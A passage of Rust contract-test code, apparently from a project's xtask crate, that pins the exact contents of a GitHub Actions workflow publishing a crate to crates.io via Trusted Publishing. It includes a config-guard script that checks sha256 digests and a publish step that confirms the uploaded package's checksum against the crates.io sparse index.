    "set -euo pipefail",
    "if ! command -v curl >/dev/null 2>&1; then",
    "echo \"::error::environment error: curl is not available on this runner. The published package digest cannot be checked, so the publish is not started.\"",
    "exit 1",
    "fi",
    "if ! command -v jq >/dev/null 2>&1; then",
    "echo \"::error::environment error: jq is not available on this runner. The published package digest cannot be checked, so the publish is not started.\"",
    "exit 1",
    "fi",
    "if ! command -v timeout >/dev/null 2>&1; then",
    "echo \"::error::environment error: timeout is not available on this runner. The publish command cannot be bounded in time, so the publish is not started.\"",
    "exit 1",
    "fi",
    "if [[ ! \"${EXPECTED_CRATE_SHA256}\" =~ ^[0-9a-f]{64}$ ]]; then",
    "echo \"::error::the package digest from the package job is missing or malformed.\"",
    "exit 1",
    "fi",
    "CRATE=\"${RELEASE_CRATE}\"",
    "LEN=${#CRATE}",
    "if [ \"${LEN}\" -le 2 ]; then",
    "INDEX_PATH=\"${LEN}/${CRATE}\"",
    "elif [ \"${LEN}\" -eq 3 ]; then",
    "INDEX_PATH=\"3/${CRATE:0:1}/${CRATE}\"",
    "else",
    "INDEX_PATH=\"${CRATE:0:2}/${CRATE:2:2}/${CRATE}\"",
    "fi",
    "URL=\"https://index.crates.io/${INDEX_PATH}\"",
    "INDEX_BODY_FILE=\"$(mktemp \"${RUNNER_TEMP:?}/release-published-index.XXXXXX.json\")\"",
    "trap 'rm -f \"${INDEX_BODY_FILE}\"' EXIT",
    "if timeout --kill-after=30s 600s cargo publish -p \"${RELEASE_CRATE}\" --locked --no-verify; then",
    "publish_rc=0",
    "else",
    "publish_rc=$?",
    "fi",
    "unset CARGO_REGISTRY_TOKEN",
];

/// `cargo publish` の実行を固定する（codex round 10 の P1 で公開と事後照合を 1 つのステップにまとめた後の形）。
/// publish ジョブで `cargo publish` の綴りを含む行は `PUBLISH_CARGO_PUBLISH_LINES` と完全一致（実行は
/// `if cargo publish ...; then` の 1 行だけ。`--no-verify` を外す・`--token` を足す・素で書いて終了コードを
/// 保持しない形は全て拒否）。トークンを持つステップの `run:` の先頭から `unset CARGO_REGISTRY_TOKEN` までは
/// `PUBLISH_TOKEN_SCOPE_LINES` と完全一致（トークンが見える範囲で動くものを固定し、`unset` を消す・curl の
/// 後ろへ移す形を拒否する）。
fn check_publish_command(contents: &str) -> Result<(), String> {
    let Jobs { publish, .. } = jobs(contents)?;
    // ステップ名（`name:` の値）は除き、実行側・固定文の綴りだけを集める。
    let found: Vec<&str> = publish
        .lines()
        .filter(|l| !l.trim_start().trim_start_matches("- ").starts_with("name:"))
        .filter(|l| l.contains("cargo publish"))
        .map(str::trim)
        .collect();
    if found != PUBLISH_CARGO_PUBLISH_LINES {
        return Err(format!(
            "publish ジョブの `cargo publish` を含む行が所定の行（実行は終了コードを保持する 1 行だけ）と一致しない: {found:?}"
        ));
    }
    let steps = split_steps(&publish)?;
    let step = steps
        .iter()
        .find(|s| nested_value(s, "env", "CARGO_REGISTRY_TOKEN").is_some())
        .ok_or("トークンを持つ `cargo publish` ステップが無い")?;
    let script = guard_script(step)?;
    let lines: Vec<&str> = script
        .lines()
        .map(str::trim)
        .filter(|l| !l.is_empty())
        .collect();
    let n = PUBLISH_TOKEN_SCOPE_LINES.len();
    if lines.len() < n || lines[..n] != PUBLISH_TOKEN_SCOPE_LINES {
        return Err(format!(
            "`cargo publish` ステップの run の先頭から `unset CARGO_REGISTRY_TOKEN` までが所定の {n} 行と一致しない（トークンが見える範囲）: {:?}",
            &lines[..n.min(lines.len())]
        ));
    }
    Ok(())
}

// 注意（`strip_comments` と固定本文）: `strip_comments` は `#` で始まる行を全て消すため、`run: |` 内の
// `#` 行も除去される。したがって `VERIFY_STEPS` / `PUBLISH_*_STEP` の固定本文には、行継続（`\`）・
// ヒアドキュメント・複数行クォートを入れない（入れるとコメント除去が本文の意味を変え、固定の意図とずれる）。
/// publish ジョブのステップ列の許可リスト（コメント除去後・ステップ名）。
/// 公開と事後照合は 1 つのステップ（最後）にまとめる（codex round 10 の P1）。
const PUBLISH_STEP_NAMES: [&str; 7] = [
    "\"guard: 承認 SHA（expected_sha）の検証\"",
    "Checkout",
    "\"guard: Cargo と rustup の設定の検査\"",
    "Setup Rust toolchain",
    "\"guard: パッケージのダイジェスト照合\"",
    "\"auth: crates.io Trusted Publishing\"",
    PUBLISH_STEP_NAME,
];

/// checkout ステップ本体（コメント除去後）の固定内容。
const PUBLISH_CHECKOUT_STEP: &str = "      - name: Checkout
        uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1
        with:
          ref: ${{ github.sha }}
          submodules: false
          persist-credentials: false
";

/// 設定の検査ステップ本体の固定内容（イシュー #3943）。checkout の直後・Setup（rustup）より前に置く。
/// `id-token: write` を持つジョブで rustup / Cargo が読む設定（`rust-toolchain.toml`・`.cargo/config.toml`）を
/// 起動前に検査する。検査の本体は共通スクリプト（`CONFIG_GUARD_SCRIPT_PATH`）にまとめ、4 ジョブとも
/// この 1 行の `run:` で呼ぶ（独自ロジックを YAML に複製しない、`.claude/rules/ci.md`）。スクリプトは
/// 承認 SHA の checkout の一部で、全文を `CONFIG_GUARD_SCRIPT` が固定する。
const PUBLISH_CONFIG_GUARD_STEP: &str = r###"      - name: "guard: Cargo と rustup の設定の検査"
        run: bash tools/ci/release-config-guard.sh
"###;

/// 設定検査ステップが呼ぶ共通スクリプトのリポジトリルートからの相対パス。
const CONFIG_GUARD_SCRIPT_PATH: &str = "tools/ci/release-config-guard.sh";

/// 設定検査の共通スクリプト（`tools/ci/release-config-guard.sh`）の全文固定。bash と coreutils のみで、
/// cargo も rustup も呼ばない。固定値（sha256）は `release_cargo_config_contract.rs` が実ファイルと突き合わせる。
const CONFIG_GUARD_SCRIPT: &str = r###"#!/usr/bin/env bash
# release.yml の package・build・verify・publish の 4 ジョブが、checkout の直後かつ
# rustup の起動より前に呼ぶ「Cargo と rustup の設定の検査」の共通実装（イシュー #3943）。
#
# 目的: 後続の `rustup show` と `cargo package` / `cargo publish` が読む
# `rust-toolchain.toml`・`.cargo/config.toml` を、`rustc-wrapper`・`runner`・`[source]`・
# `credential-provider`・`path` 指定のツールチェーン等による外部プロセスの実行や
# 送出先の差し替えから守る。sha256 の固定値の照合、シンボリックリンクとレガシー設定の拒否、
# `crates/` 配下の設定の不在を、bash と coreutils（sha256sum・cut・find）だけで検査する。
# cargo・rustup・ネットワークは使わない。違反は固定文の `::error::` で止める（fail-closed）。
#
# 前提: 作業ディレクトリはリポジトリルート（承認 SHA の checkout 直下）。本ファイルは
# `ref: github.sha`（`expected_sha` 検証済み）の checkout の一部であり、信頼の範囲は
# 従来 YAML に直書きしていたガード（同じコミットの release.yml）と同じ。
# 固定値は契約テスト（release_cargo_config_contract.rs）が実ファイルの sha256 と突き合わせ、
# 本ファイルの全文は workflow_release_expected_sha_contract.rs が固定する。

set -euo pipefail
if [ ! -f Cargo.toml ] || [ ! -d crates ]; then
  echo "::error::run this script from the repository root."
  exit 1
fi
expected_cargo_config_sha256="9ae4080dbb9da2fadf01a73b18999176e03985758beec0a5b65e3fc85ae45cca"
expected_toolchain_sha256="e5cc0545f232bde807bd9394c2433322d1cd2cf42b060ceab2ac7329bc9cdaa2"
if [ -L .cargo ] || [ ! -d .cargo ]; then
  echo "::error::.cargo must be a regular directory, not a symbolic link."
  exit 1
fi
for f in .cargo/config.toml rust-toolchain.toml; do
  if [ -L "${f}" ] || [ ! -f "${f}" ]; then
    echo "::error::a pinned Cargo or rustup configuration file is missing or is not a regular file."
    exit 1
  fi
done
if [ -e .cargo/config ] || [ -L .cargo/config ] || [ -e rust-toolchain ] || [ -L rust-toolchain ]; then
  echo "::error::a legacy Cargo or rustup configuration file exists."
  exit 1
fi
if [ -L crates ] || [ ! -d crates ]; then
  echo "::error::crates must be a regular directory, not a symbolic link."
  exit 1
fi
nested="$(find -P crates \( -name rust-toolchain -o -name rust-toolchain.toml -o -name .cargo \) -print -quit)"
if [ -n "${nested}" ]; then
  echo "::error::a Cargo or rustup configuration exists under crates/."
  exit 1
fi
actual_cargo_config_sha256="$(sha256sum -- .cargo/config.toml | cut -d ' ' -f 1)"
actual_toolchain_sha256="$(sha256sum -- rust-toolchain.toml | cut -d ' ' -f 1)"
if [ "${actual_cargo_config_sha256}" != "${expected_cargo_config_sha256}" ]; then
  echo "::error::.cargo/config.toml does not match the pinned digest."
  exit 1
fi
if [ "${actual_toolchain_sha256}" != "${expected_toolchain_sha256}" ]; then
  echo "::error::rust-toolchain.toml does not match the pinned digest."
  exit 1
fi
"###;

/// publish ジョブの checkout ステップ本体（コメント除去後）の固定内容。package・build の checkout
/// （`PUBLISH_CHECKOUT_STEP`）に、時間の予算の一部としての上限（`timeout-minutes`、codex round 12 の P1）を足した形。
const PUBLISH_JOB_CHECKOUT_STEP: &str = "      - name: Checkout
        timeout-minutes: 3
        uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1
        with:
          ref: ${{ github.sha }}
          submodules: false
          persist-credentials: false
";

/// setup（rustup）ステップ本体の固定内容。上限（`timeout-minutes`）は時間の予算の一部（codex round 12 の P1）。
const PUBLISH_SETUP_STEP: &str = "      - name: Setup Rust toolchain
        timeout-minutes: 5
        run: |
          set -euo pipefail
          if ! command -v rustup >/dev/null 2>&1 || ! rustup --version >/dev/null 2>&1; then
            echo \"::error::environment error: rustup is not available on this runner (not installed or broken). Network installation is intentionally not performed in the release jobs.\"
            exit 1
          fi
          rustup show
";

/// package のダイジェストと照合するステップ本体の固定内容（イシュー #3943）。認証より前に置く。
/// 検証した成果物と公開する成果物を結び付けるため、公開ジョブで同じ手順（`cargo package --locked --no-verify`）
/// により .crate を作り、sha256 を package ジョブの出力と照合する。`CARGO_REGISTRY_TOKEN` を持たない。
/// 先頭で、公開後の事後照合が使う curl・jq の有無を確かめ、どちらか一方でも無ければ認証・公開の前に
/// 固定文の環境エラーで止める（codex round 9 の P1。公開は取り消せないため、事後照合を実行できない
/// runner では公開を始めない）。同じ位置で、公開の上限に使う coreutils の timeout の有無も確かめる
/// （codex round 12 の P1。上限なしで公開へ進まない）。ステップの上限（`timeout-minutes`）は時間の予算の一部。
const PUBLISH_DIGEST_STEP: &str = "      - name: \"guard: パッケージのダイジェスト照合\"
        timeout-minutes: 5
        env:
          EXPECTED_CRATE_SHA256: ${{ needs.package.outputs.crate_sha256 }}
          CARGO_TARGET_DIR: ${{ runner.temp }}/fandhe-frontend-release-target
        run: |
          set -euo pipefail
          package_crate() {
            cargo package -p \"${RELEASE_CRATE}\" --locked --no-verify
            crates=( \"${CARGO_TARGET_DIR}/package/${RELEASE_CRATE}-\"[0-9]*.crate )
            if [ \"${#crates[@]}\" -ne 1 ] || [ ! -f \"${crates[0]}\" ]; then
              echo \"::error::expected exactly one packaged .crate file for the release crate.\"
              exit 1
            fi
            crate_sha256=\"$(sha256sum -- \"${crates[0]}\" | cut -d ' ' -f 1)\"
            if [[ ! \"${crate_sha256}\" =~ ^[0-9a-f]{64}$ ]]; then
              echo \"::error::the computed package digest is not a 64-character lowercase hexadecimal value.\"
              exit 1
            fi
          }
          require_expected_digest() {
            if [[ ! \"${EXPECTED_CRATE_SHA256}\" =~ ^[0-9a-f]{64}$ ]]; then
              echo \"::error::the package digest from the package job is missing or malformed.\"
              exit 1
            fi
          }
          compare_digest() {
            if [ \"${crate_sha256}\" != \"${EXPECTED_CRATE_SHA256}\" ]; then
              echo \"::error::package digest mismatch: expected ${EXPECTED_CRATE_SHA256}, actual ${crate_sha256}. The toolchain or Cargo may differ between the jobs.\"
              exit 1
            fi
          }
          if ! command -v curl >/dev/null 2>&1; then
            echo \"::error::environment error: curl is not available on this runner. It is required to check the published package digest, so the publish is not started.\"
            exit 1
          fi
          if ! command -v jq >/dev/null 2>&1; then
            echo \"::error::environment error: jq is not available on this runner. It is required to check the published package digest, so the publish is not started.\"
            exit 1
          fi
          if ! command -v timeout >/dev/null 2>&1; then
            echo \"::error::environment error: timeout is not available on this runner. It is required to bound the time of the publish command, so the publish is not started.\"
            exit 1
          fi
          require_expected_digest
          package_crate
          compare_digest
";

/// 認証ステップ本体の固定内容。キーは `name`・`timeout-minutes`・`id`・`uses` だけ（`with` / `env` / `if` 等を
/// 持たない）。上限は時間の予算の一部（codex round 12 の P1）。
const PUBLISH_AUTH_STEP: &str = "      - name: \"auth: crates.io Trusted Publishing\"
        timeout-minutes: 2
        id: auth
        uses: rust-lang/crates-io-auth-action@3268eb413133e2960fa4ae0e963ca76380c54cd9 # v1.0.6
";

/// 公開と事後照合を 1 つにまとめたステップ（publish の最後のステップ）の名前（codex round 10 の P1、イシュー #3943）。
const PUBLISH_STEP_NAME: &str = "\"publish: cargo publish と公開物のダイジェストの事後照合\"";

/// 公開と事後照合のステップ本体の固定内容（コメント除去後）。
///
/// まとめた理由（codex round 10 の P1）: crates.io がアップロードを受理した後でも、応答の受信や index への
/// 反映待ちの通信エラーで `cargo publish` は非ゼロで終わり得る。照合を別のステップに置くと、公開のステップの
/// 失敗で GitHub Actions が照合を既定でスキップし、公開されたかどうかも、送ったバイト列が照合済みかどうかも
/// 分からないまま残る。そこで終了コードを `publish_rc` に保持し（`set -e` の下でも止めない）、終了コードに
/// かかわらず事後照合を行い、結果（成功・一致だが `cargo publish` は失敗・不一致・未確認）を固定文で出す。
///
/// 事後照合（codex round 8 の P1）: `cargo publish` は作成済みの .crate を受け取れず、送るバイト列を公開前に
/// 照合できないため、公開の直後に crates.io の sparse index にある当該版の `cksum`（アップロードされた .crate の
/// sha256）を package の値と照合する。取り消しはできない（検知だけ）。版の行が index に現れるまで 20 秒間隔で
/// 最大 15 回取得し直す。
///
/// 公開の上限（codex round 12 の P1）: `cargo publish` は coreutils の timeout で 600 秒（KILL まで 30 秒）に
/// 制限する。上限に達したときの終了コード（124・137）も非 0 として保持され、事後照合へ進む。
///
/// トークン: `env` は版・期待値・`CARGO_REGISTRY_TOKEN`・`CARGO_TARGET_DIR` の 4 つ。トークンを持つ間に動くのは
/// curl・jq・timeout の存在確認・期待値の形式確認・URL の計算・一時ファイルの作成と `cargo publish` だけで、
/// `cargo publish` の直後、curl・jq を呼ぶ前に `unset CARGO_REGISTRY_TOKEN` する。版は `unset` より後の
/// jq の引数 1 行だけで使う（イシュー #3939 の「トークンを扱うステップは版を持たない」は、まとめたことで
/// 成り立たなくなったため、この形に置き換えた）。
const PUBLISH_STEP: &str = r###"      - name: "publish: cargo publish と公開物のダイジェストの事後照合"
        env:
          RELEASE_VERSION: ${{ inputs.version }}
          EXPECTED_CRATE_SHA256: ${{ needs.package.outputs.crate_sha256 }}
          CARGO_REGISTRY_TOKEN: ${{ steps.auth.outputs.token }}
          CARGO_TARGET_DIR: ${{ runner.temp }}/fandhe-frontend-release-target
        run: |
          set -euo pipefail
          if ! command -v curl >/dev/null 2>&1; then
            echo "::error::environment error: curl is not available on this runner. The published package digest cannot be checked, so the publish is not started."
            exit 1
          fi
          if ! command -v jq >/dev/null 2>&1; then
            echo "::error::environment error: jq is not available on this runner. The published package digest cannot be checked, so the publish is not started."
            exit 1
          fi
          if ! command -v timeout >/dev/null 2>&1; then
            echo "::error::environment error: timeout is not available on this runner. The publish command cannot be bounded in time, so the publish is not started."
            exit 1
          fi
          if [[ ! "${EXPECTED_CRATE_SHA256}" =~ ^[0-9a-f]{64}$ ]]; then
            echo "::error::the package digest from the package job is missing or malformed."
            exit 1
          fi
          CRATE="${RELEASE_CRATE}"
          LEN=${#CRATE}
          if [ "${LEN}" -le 2 ]; then
            INDEX_PATH="${LEN}/${CRATE}"
          elif [ "${LEN}" -eq 3 ]; then
            INDEX_PATH="3/${CRATE:0:1}/${CRATE}"
          else
            INDEX_PATH="${CRATE:0:2}/${CRATE:2:2}/${CRATE}"
          fi
          URL="https://index.crates.io/${INDEX_PATH}"
          INDEX_BODY_FILE="$(mktemp "${RUNNER_TEMP:?}/release-published-index.XXXXXX.json")"
          trap 'rm -f "${INDEX_BODY_FILE}"' EXIT
          if timeout --kill-after=30s 600s cargo publish -p "${RELEASE_CRATE}" --locked --no-verify; then
            publish_rc=0
          else
            publish_rc=$?
          fi
          unset CARGO_REGISTRY_TOKEN
          published_cksum=""
          attempt=1
          while [ "${attempt}" -le 15 ]; do
            if curl --fail --silent --show-error --connect-timeout 10 --max-time 30 -o "${INDEX_BODY_FILE}" "${URL}"; then
              if ! published_cksum="$(jq -rs --arg v "${RELEASE_VERSION}" '[.[] | select(.vers == $v)] | if length == 0 then "" elif length == 1 and (.[0].cksum | type) == "string" and (.[0].cksum | length) == 64 and (.[0].cksum | explode | all(.[]; (. >= 48 and . <= 57) or (. >= 97 and . <= 102))) then .[0].cksum else "invalid" end' "${INDEX_BODY_FILE}")"; then
                published_cksum=""
              fi
              if [ -n "${published_cksum}" ]; then
                break
              fi
            fi
            if [ "${attempt}" -lt 15 ]; then
              sleep 20 || true
            fi
            attempt=$((attempt + 1))
          done
          if [ -z "${published_cksum}" ]; then
            if [ "${publish_rc}" -ne 0 ]; then
              echo "::error::cargo publish failed, and the published version did not appear in the crates.io sparse index within the retry limit. The publish result is unconfirmed: the upload may or may not have been accepted. The crate owner must check crates.io and the sparse index before publishing this version again or yanking it."
            else
              echo "::error::cargo publish exited with status 0, but the published version did not appear in the crates.io sparse index within the retry limit. The publish result is unconfirmed. The crate owner must check crates.io and the sparse index and decide whether to yank this version."
            fi
            exit 1
          fi
          if [[ ! "${published_cksum}" =~ ^[0-9a-f]{64}$ ]]; then
            echo "::error::the crates.io sparse index does not have exactly one 64-character lowercase hexadecimal cksum for this version. The publish cannot be undone; the crate owner must decide whether to yank this version."
            exit 1
          fi
          if [ "${published_cksum}" != "${EXPECTED_CRATE_SHA256}" ]; then
            echo "expected-crate-sha256=${EXPECTED_CRATE_SHA256}"
            echo "published-index-cksum=${published_cksum}"
            echo "::error::published package digest mismatch: the crates.io index cksum for this version differs from the package job digest. The publish cannot be undone; the crate owner must decide whether to yank this version."
            exit 1
          fi
          echo "release-published-cksum=${published_cksum}"
          if [ "${publish_rc}" -ne 0 ]; then
            echo "::error::cargo publish failed, but the crates.io sparse index has this version with the verified cksum. The package is published as verified; do not publish this version again, and check the cargo publish log for the cause."
            exit 1
          fi
"###;

/// publish ジョブのヘッダ（`publish:` から `steps:` の直前まで、コメント除去後）の固定内容。
/// ジョブの `env` はステップの `env` と合成され、`defaults` / `container` / `services` も
/// 全ステップへ効くため、`env`（`CARGO_HTTP_PROXY`・`BASH_ENV` 等）を含め完全一致で固定する。
const PUBLISH_JOB_HEADER: &str = "  publish:
    name: \"publish: cargo publish (${{ inputs.crate }})（環境 crates-io-release）\"
    needs: [package, build, verify]
    if: ${{ inputs.mode == 'publish' }}
    runs-on: ubuntu-latest
    timeout-minutes: 45
    environment: crates-io-release
    permissions:
      contents: read
      id-token: write
    env:
      RELEASE_CRATE: ${{ inputs.crate }}
";

/// publish ジョブ先頭の guard ステップ本体（コメント除去後）の固定内容。
const PUBLISH_GUARD_STEP: &str = "      - name: \"guard: 承認 SHA（expected_sha）の検証\"
        shell: bash
        env:
          RELEASE_MODE: ${{ inputs.mode }}
          RELEASE_EXPECTED_SHA: ${{ inputs.expected_sha }}
          RELEASE_RUN_SHA: ${{ github.sha }}
        run: |
          set -euo pipefail
          if [ \"${RELEASE_MODE}\" = \"publish\" ] && [ -z \"${RELEASE_EXPECTED_SHA}\" ]; then
            echo \"::error::expected_sha is required when mode is publish.\"
            exit 1
          fi
          if [ -n \"${RELEASE_EXPECTED_SHA}\" ]; then
            if [[ ! \"${RELEASE_EXPECTED_SHA}\" =~ ^[0-9a-f]{40}$ ]]; then
              echo \"::error::expected_sha must be a 40-character lowercase hexadecimal commit SHA.\"
              exit 1
            fi
            if [ \"${RELEASE_EXPECTED_SHA}\" != \"${RELEASE_RUN_SHA}\" ]; then
              echo \"::error::expected_sha does not match the commit this workflow run resolved (github.sha). The branch may have advanced after the SHA was approved.\"
              exit 1
            fi
          fi
";

/// ワークフロー直下のキー（インデント 0 の行）の許可リスト。直下の `env:` / `defaults:` は
/// 全ジョブの全ステップへ効くため、現れたら拒否される（キーの並びごと固定）。
const TOP_LEVEL_LINES: [&str; 5] = [
    "name: release",
    "on:",
    "permissions:",
    "concurrency:",
    "jobs:",
];

/// ワークフロー直下のキーを許可リストと完全一致させる（`env` / `defaults` の混入を拒否）。
fn check_top_level_keys(contents: &str) -> Result<(), String> {
    let body = strip_comments(contents);
    let lines: Vec<&str> = body
        .lines()
        .filter(|l| !l.trim().is_empty() && !l.starts_with([' ', '\t']))
        .map(str::trim_end)
        .collect();
    if lines != TOP_LEVEL_LINES {
        return Err(format!(
            "ワークフロー直下のキーが許可リストと一致しない（`env` / `defaults` 等は不可）: {lines:?}"
        ));
    }
    Ok(())
}

/// publish ジョブのヘッダ（`steps:` より前）が固定内容と完全一致すること。
fn check_publish_header(contents: &str) -> Result<(), String> {
    let Jobs { publish, .. } = jobs(contents)?;
    let at = publish
        .find("\n    steps:")
        .ok_or("publish に steps が無い")?;
    let header: String = publish[1..at + 1]
        .lines()
        .filter(|l| !l.trim().is_empty())
        .map(|l| format!("{l}\n"))
        .collect();
    if header != PUBLISH_JOB_HEADER {
        return Err(format!(
            "publish ジョブのヘッダ（`steps:` より前）が固定内容と一致しない: {header:?}"
        ));
    }
    Ok(())
}

/// publish ジョブのステップ列を許可リストと完全一致させる（`id-token: write` を持つジョブで
/// 任意コード・`build.rs` / proc-macro を走らせない前提と、プロキシ・別レジストリ・認証 action の
/// `with` / `env` による短期トークンの流出を防ぐ。検証ビルドは verify ジョブが担い、publish は `--no-verify`）。
fn check_publish_steps(contents: &str) -> Result<(), String> {
    let Jobs { publish, .. } = jobs(contents)?;
    let steps = split_steps(&publish)?;
    let names: Vec<String> = steps
        .iter()
        .map(|s| {
            step_keys(s)
                .into_iter()
                .find(|(k, _)| k == "name")
                .map(|(_, v)| v)
                .unwrap_or_default()
        })
        .collect();
    if names != PUBLISH_STEP_NAMES {
        return Err(format!(
            "publish のステップ名の並びが許可リストと一致しない: {names:?}"
        ));
    }
    for (i, want) in [
        (0, PUBLISH_GUARD_STEP),
        (1, PUBLISH_JOB_CHECKOUT_STEP),
        (2, PUBLISH_CONFIG_GUARD_STEP),
        (3, PUBLISH_SETUP_STEP),
        (4, PUBLISH_DIGEST_STEP),
        (5, PUBLISH_AUTH_STEP),
        (6, PUBLISH_STEP),
    ] {
        if steps[i] != want {
            return Err(format!(
                "publish のステップ `{}` の本文が固定内容と一致しない",
                names[i]
            ));
        }
    }
    Ok(())
}

/// Trusted Publishing 固有の契約（イシュー #3944）とダイジェストの結び付け（イシュー #3943）。
/// `check_all` から呼ぶ。
fn check_trusted_publishing(contents: &str) -> Result<(), String> {
    check_permissions_scope(contents)?;
    check_auth_action(contents)?;
    check_auth_output_reference(contents)?;
    check_publish_command(contents)?;
    check_config_guard(contents, "package")?;
    check_config_guard(contents, "build")?;
    check_config_guard(contents, "verify")?;
    check_config_guard(contents, "publish")?;
    check_config_guard_bodies_identical(contents)?;
    check_publish_postcheck_tools_precheck(contents)?;
    check_package_cargo_commands(contents)?;
    check_package_extras(contents)?;
    check_build_job(contents)?;
    check_verify_build_code(contents)?;
    check_digest_binding(contents)?;
    check_published_digest(contents)?;
    check_publish_time_budget(contents)
}

/// `job`（`JOB_ORDER` の 1 つ）のジョブ本文をコメント除去後に返す。
fn job_text(contents: &str, job: &str) -> Result<String, String> {
    let Jobs {
        package,
        build,
        verify,
        publish,
    } = jobs(contents)?;
    match job {
        "package" => Ok(package),
        "build" => Ok(build),
        "verify" => Ok(verify),
        "publish" => Ok(publish),
        _ => Err(format!("未知のジョブ: {job}")),
    }
}

/// 設定検査ステップ（イシュー #3943）の位置と検査内容を、`job`（package・build・verify・publish）ごとに個別に確かめる。
/// 位置は checkout の後・Setup（rustup）の前（rustup / cargo が設定を読む前）。本文の全文固定とは別に、
/// 検査行（シンボリックリンク・レガシー名・`crates/` 配下の探索・sha256 照合・固定文の停止）が
/// 残っていることと、cargo / rustup を呼ばないことを確かめる（全文固定の定数を直しても外れないようにする）。
/// package はダイジェストを確定するジョブ、build は照合済みの .crate を検証ビルドするジョブ、verify は publish が
/// 前提にする dry-run を行うジョブ（codex round 9 の P1）、publish は OIDC 権限を持つジョブで、いずれも rustup と
/// cargo がリポジトリの設定を読む前に検査する。
fn check_config_guard(contents: &str, job: &str) -> Result<(), String> {
    let text = job_text(contents, job)?;
    let steps = split_steps(&text)?;
    let name = "\"guard: Cargo と rustup の設定の検査\"";
    let g = step_index(&steps, name).ok_or(format!("{job} に設定検査ステップが無い"))?;
    let checkout = step_index(&steps, "Checkout").ok_or(format!("{job} に Checkout が無い"))?;
    let setup =
        step_index(&steps, "Setup Rust toolchain").ok_or(format!("{job} に Setup が無い"))?;
    if !(checkout < g && g < setup) {
        return Err(format!(
            "{job} の設定検査は checkout の後・Setup（rustup）より前でなければならない"
        ));
    }
    if handles_token(&steps[g]) {
        return Err(format!("{job} の設定検査ステップがトークンを扱っている"));
    }
    // `run:` は共通スクリプトを `bash` で呼ぶ 1 行だけ（`sh`・`source`・`.`・引数・別スクリプト・
    // `run: |` の複数行はいずれも不一致）。
    let run_lines: Vec<&str> = steps[g]
        .lines()
        .filter(|l| l.trim_start().starts_with("run:"))
        .collect();
    if run_lines != [CONFIG_GUARD_RUN_LINE] {
        return Err(format!(
            "{job} の設定検査ステップの run が `bash {CONFIG_GUARD_SCRIPT_PATH}` の 1 行ではない: {run_lines:?}"
        ));
    }
    check_config_guard_script_lines(&read_config_guard_script())
}

/// 設定検査ステップの `run:` 行（インデント 8）。
const CONFIG_GUARD_RUN_LINE: &str = "        run: bash tools/ci/release-config-guard.sh";

/// 共通スクリプトの実ファイル（リポジトリルートからの `CONFIG_GUARD_SCRIPT_PATH`）。
fn read_config_guard_script() -> String {
    let root = PathBuf::from(env!("CARGO_MANIFEST_DIR"))
        .parent()
        .and_then(|p| p.parent())
        .expect("crates/xtask/ から 2 段上でワークスペースルートに到達する")
        .to_path_buf();
    std::fs::read_to_string(root.join(CONFIG_GUARD_SCRIPT_PATH))
        .unwrap_or_else(|e| panic!("{CONFIG_GUARD_SCRIPT_PATH} の読み込みに失敗した: {e}"))
}

/// 共通スクリプトに検査行が残っていること（シンボリックリンク・レガシー名・`crates/` 配下の探索・sha256 照合・
/// 固定文の停止）と、cargo / rustup を呼ばないこと。全文固定（`CONFIG_GUARD_SCRIPT`）の定数を直しても
/// 検査が外れないよう、別に確かめる。
fn check_config_guard_script_lines(script: &str) -> Result<(), String> {
    for required in [
        "if [ -L .cargo ] || [ ! -d .cargo ]; then",
        "if [ -L \"${f}\" ] || [ ! -f \"${f}\" ]; then",
        "if [ -e .cargo/config ] || [ -L .cargo/config ] || [ -e rust-toolchain ] || [ -L rust-toolchain ]; then",
        "if [ -L crates ] || [ ! -d crates ]; then",
        "find -P crates \\( -name rust-toolchain -o -name rust-toolchain.toml -o -name .cargo \\) -print -quit",
        "if [ -n \"${nested}\" ]; then",
        "sha256sum -- .cargo/config.toml",
        "sha256sum -- rust-toolchain.toml",
        "if [ \"${actual_cargo_config_sha256}\" != \"${expected_cargo_config_sha256}\" ]; then",
        "if [ \"${actual_toolchain_sha256}\" != \"${expected_toolchain_sha256}\" ]; then",
    ] {
        if !script.lines().any(|l| l.contains(required)) {
            return Err(format!(
                "設定検査スクリプトに検査行 `{required}` が無い"
            ));
        }
    }
    // 検査は 6 系統（.cargo・crates・通常ファイル・レガシー・crates 配下・sha256 2 件）と、ルート確認で、停止は 8 箇所以上。
    let exits = script.matches("exit 1").count();
    if exits < 8 {
        return Err(format!(
            "設定検査スクリプトの `exit 1` が {exits} 個（8 個以上必要）"
        ));
    }
    // cargo / rustup を起動前の検査では呼ばない（コメント行・エラー文の英単語は除く）。
    for l in script
        .lines()
        .filter(|l| !l.trim_start().starts_with("echo") && !l.trim_start().starts_with('#'))
    {
        if l.split_whitespace().any(|w| w == "cargo" || w == "rustup") {
            return Err(format!(
                "設定検査スクリプトが cargo / rustup を呼んでいる: {l}"
            ));
        }
    }
    Ok(())
}

/// 共通スクリプトの本文が全文固定（`CONFIG_GUARD_SCRIPT`）と一致すること。
fn check_config_guard_script_text(script: &str) -> Result<(), String> {
    if script != CONFIG_GUARD_SCRIPT {
        return Err(format!(
            "{CONFIG_GUARD_SCRIPT_PATH} の本文が固定内容と一致しない"
        ));
    }
    Ok(())
}

/// `git ls-files -s <path>` の出力が通常ファイル（モード 100644 / 100755）の 1 件であること。
/// シンボリックリンク（120000）・サブモジュール（160000）・未追跡（空）・複数件は拒否する。
fn check_config_guard_git_mode(out: &str) -> Result<(), String> {
    let mut lines = out.lines();
    let (Some(line), None) = (lines.next(), lines.next()) else {
        return Err(format!(
            "{CONFIG_GUARD_SCRIPT_PATH} が git で追跡された 1 件として見つからない: {out:?}"
        ));
    };
    let (meta, path) = line.split_once('\t').unwrap_or((line, ""));
    let mode = meta.split(' ').next().unwrap_or("");
    if path != CONFIG_GUARD_SCRIPT_PATH || !matches!(mode, "100644" | "100755") {
        return Err(format!(
            "{CONFIG_GUARD_SCRIPT_PATH} が git 上で通常ファイルではない（モード {mode}）: {line}"
        ));
    }
    Ok(())
}

/// `root` からの `rel` の各要素（ディレクトリ・ファイル）が作業ツリーでシンボリックリンクでないこと。
fn check_no_symlink_components(root: &Path, rel: &str) -> Result<(), String> {
    let mut cur = root.to_path_buf();
    for part in rel.split('/') {
        cur.push(part);
        let meta = std::fs::symlink_metadata(&cur)
            .map_err(|e| format!("{} を調べられない: {e}", cur.display()))?;
        if meta.file_type().is_symlink() {
            return Err(format!("{rel} の要素 `{part}` がシンボリックリンクである"));
        }
    }
    Ok(())
}

